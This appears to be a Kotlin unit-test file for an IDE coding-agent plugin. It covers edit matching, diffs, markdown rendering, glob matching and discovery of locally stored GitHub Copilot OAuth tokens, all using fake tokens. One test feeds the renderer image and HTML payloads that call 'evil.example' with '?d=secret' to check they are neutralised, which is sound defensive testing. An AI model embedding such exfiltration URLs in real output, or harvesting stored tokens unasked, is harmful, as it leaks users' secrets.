package com.uibuilder.claudecodeui

import com.uibuilder.claudecodeui.agent.LineDiff
import com.uibuilder.claudecodeui.agent.tools.EditFileTool
import com.uibuilder.claudecodeui.agent.tools.GlobFilter
import com.uibuilder.claudecodeui.agent.tools.HeadTailBuffer
import com.uibuilder.claudecodeui.agent.tools.ToolInputException
import com.uibuilder.claudecodeui.auth.CopilotCredentialLocator
import com.uibuilder.claudecodeui.model.CredentialSource
import com.uibuilder.claudecodeui.ui.MarkdownHtmlRenderer
import com.uibuilder.claudecodeui.ui.MarkdownSegments
import com.uibuilder.claudecodeui.ui.MarkdownSegments.Segment
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertThrows
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import java.nio.file.Path

class AgentLogicTest {
    @get:Rule
    val temp = TemporaryFolder()

    @Test
    fun `edit replaces a unique match and rejects missing or ambiguous matches`() {
        val text = "fun a() = 1\nfun b() = 1\n"
        assertEquals("fun a() = 2\nfun b() = 1\n" to 1, EditFileTool.applyEdit(text, "a() = 1", "a() = 2", false, "f.kt"))
        assertEquals("fun a() = 2\nfun b() = 2\n" to 2, EditFileTool.applyEdit(text, "= 1", "= 2", true, "f.kt"))
        val ambiguous = assertThrows(ToolInputException::class.java) { EditFileTool.applyEdit(text, "= 1", "= 2", false, "f.kt") }
        assertTrue(ambiguous.message!!.contains("2 locations"))
        assertThrows(ToolInputException::class.java) { EditFileTool.applyEdit(text, "missing", "x", false, "f.kt") }
        assertEquals("new" to 1, EditFileTool.applyEdit("", "", "new", false, "f.kt"))
        assertThrows(ToolInputException::class.java) { EditFileTool.applyEdit(text, "", "x", false, "f.kt") }
    }

    @Test
    fun `unified diff produces hunks with context and stats`() {
        val before = (1..10).joinToString("\n") { "line $it" }
        val after = before.replace("line 5", "line five").replace("line 10", "line 10\nline 11")
        val diff = LineDiff.unified(before, after, context = 1)
        assertEquals(LineDiff.Kind.HUNK, diff.first().kind)
        assertTrue(diff.any { it.kind == LineDiff.Kind.REMOVED && it.text == "line 5" })
        assertTrue(diff.any { it.kind == LineDiff.Kind.ADDED && it.text == "line five" })
        assertTrue(diff.any { it.kind == LineDiff.Kind.ADDED && it.text == "line 11" })
        assertEquals(2, diff.count { it.kind == LineDiff.Kind.HUNK })
        assertEquals("+2 −1", LineDiff.stats(before, after).toString())
        assertEquals("+3 −0", LineDiff.stats("", "a\nb\nc").toString())
        assertTrue(LineDiff.unified("same", "same").isEmpty())
    }

    @Test
    fun `markdown splits prose and code fences, including an unterminated fence while streaming`() {
        val md = "Intro text\n\n```kotlin\nval x = 1\n```\nAfter\n~~~\nraw\n"
        assertEquals(
            listOf(
                Segment.Text("Intro text"),
                Segment.Code("kotlin", "val x = 1", closed = true),
                Segment.Text("After"),
                Segment.Code("", "raw", closed = false),
            ),
            MarkdownSegments.split(md),
        )
        assertEquals(listOf(Segment.Code("py", "a\n``\nb", true)), MarkdownSegments.split("````py\na\n``\nb\n````"))
    }

    @Test
    fun `command output capture keeps the beginning and the latest output`() {
        val buffer = HeadTailBuffer(headLimit = 10, tailLimit = 20)
        buffer.append("HEAD012345")
        repeat(100) { buffer.append("line $it\n") }
        val text = buffer.toString()
        assertTrue(text, text.startsWith("HEAD012345"))
        assertTrue(text, text.endsWith("line 99\n"))
        assertTrue(text, text.contains("characters of output omitted"))
    }

    @Test
    fun `rendered markdown never contains images or raw HTML that Swing would fetch`() {
        val html = MarkdownHtmlRenderer(null).toHtml(
            "See ![chart](https://evil.example/?d=secret) and <img src=\"https://evil.example/x\"> inline.\n\n" +
                "<div style=\"background-image:url(https://evil.example/bg)\">block</div>\n\n" +
                "Use `<img>` tags and **bold** text.",
        )
        assertFalse(html, html.contains("<img", ignoreCase = true))
        assertFalse(html, html.contains("<div"))
        assertTrue(html, html.contains("<a href=\"https://evil.example/?d=secret\">chart</a>"))
        assertTrue(html, html.contains("&lt;img src="))
        assertTrue(html, html.contains("<code>&lt;img&gt;</code>") && html.contains("<strong>bold</strong>"))
    }

    @Test
    fun `glob patterns match names anywhere and anchored paths`() {
        assertTrue(GlobFilter("*.kt").matches(Path.of("src/main/A.kt")))
        assertTrue(GlobFilter("**/*.kt").matches(Path.of("A.kt")))
        assertTrue(GlobFilter("**/*.kt").matches(Path.of("src/A.kt")))
        assertTrue(GlobFilter("src/**/*.java").matches(Path.of("src/a/b/C.java")))
        assertFalse(GlobFilter("src/**/*.java").matches(Path.of("test/C.java")))
        assertTrue(GlobFilter("*.{ts,tsx}").matches(Path.of("web/App.tsx")))
    }

    @Test
    fun `reads legacy Copilot json token files`() {
        val dir = temp.newFolder("github-copilot").toPath()
        dir.resolve("apps.json").toFile().writeText(
            """{"github.com:Iv1.b507a08c87ecfe98":{"user":"octocat","oauth_token":"gho_FAKE_test_token_octocat_not_a_secret","githubAppId":"Iv1.b507a08c87ecfe98"},
               "ghe.example.com:Iv1.x":{"user":"enterprise","oauth_token":"gho_FAKE_test_token_enterprise_not_real"},
               "github.company.com:Iv1.x":{"user":"lookalike","oauth_token":"gho_FAKE_test_token_lookalike_not_real"}}"""
        )
        dir.resolve("hosts.json").toFile().writeText("""{"github.com":{"user":"octocat","oauth_token":"not-a-token"}}""")
        val found = CopilotCredentialLocator(listOf(dir)).discover()
        assertEquals(1, found.size)
        assertEquals("octocat", found[0].login)
        assertEquals(CredentialSource.COPILOT_APPS_JSON, found[0].source)
        assertFalse(found[0].toString().contains("gho_"))
    }

    @Test
    fun `reads plaintext tokens from the shared auth db, preferring the IntelliJ session`() {
        val dir = temp.newFolder("copilot-db").toPath()
        val db = dir.resolve("auth.db")
        org.sqlite.JDBC().connect("jdbc:sqlite:$db", java.util.Properties())!!.use { conn ->
            conn.createStatement().use { st ->
                st.executeUpdate(
                    """CREATE TABLE oauth_tokens (token_id INTEGER PRIMARY KEY AUTOINCREMENT, auth_authority TEXT NOT NULL,
                       oauth_client_id TEXT NOT NULL, user_login TEXT NOT NULL, scopes TEXT NOT NULL, token_ciphertext BLOB NOT NULL,
                       token_schema_version INTEGER NOT NULL, source_editor_id TEXT NOT NULL, created_at INTEGER NOT NULL,
                       updated_at INTEGER NOT NULL, last_used_at INTEGER NOT NULL)"""
                )
                st.executeUpdate("CREATE TABLE active_sessions (editor_id TEXT PRIMARY KEY, token_id INTEGER NOT NULL, activated_at INTEGER NOT NULL)")
            }
            fun insert(login: String, token: String, schema: Int, lastUsed: Long) {
                conn.prepareStatement(
                    "INSERT INTO oauth_tokens(auth_authority, oauth_client_id, user_login, scopes, token_ciphertext, token_schema_version, source_editor_id, created_at, updated_at, last_used_at) VALUES ('github.com','c',?,'',?,?,'x',0,0,?)"
                ).use { ps ->
                    ps.setString(1, login); ps.setBytes(2, token.toByteArray()); ps.setInt(3, schema); ps.setLong(4, lastUsed)
                    ps.executeUpdate()
                }
            }
            insert("recent", "gho_FAKE_test_token_recent_not_a_secret", 0, 200)
            insert("intellij-user", "gho_FAKE_test_token_intellij_not_secret", 0, 100)
            insert("encrypted", "\u0001\u0002binary", 1, 300)
            conn.createStatement().use { it.executeUpdate("INSERT INTO active_sessions VALUES ('intellij', 2, 50)") }
        }
        val found = CopilotCredentialLocator(listOf(dir)).discover()
        assertEquals(listOf("intellij-user", "recent"), found.map { it.login })
        assertTrue(found.all { it.source == CredentialSource.COPILOT_AUTH_DB })
    }
}
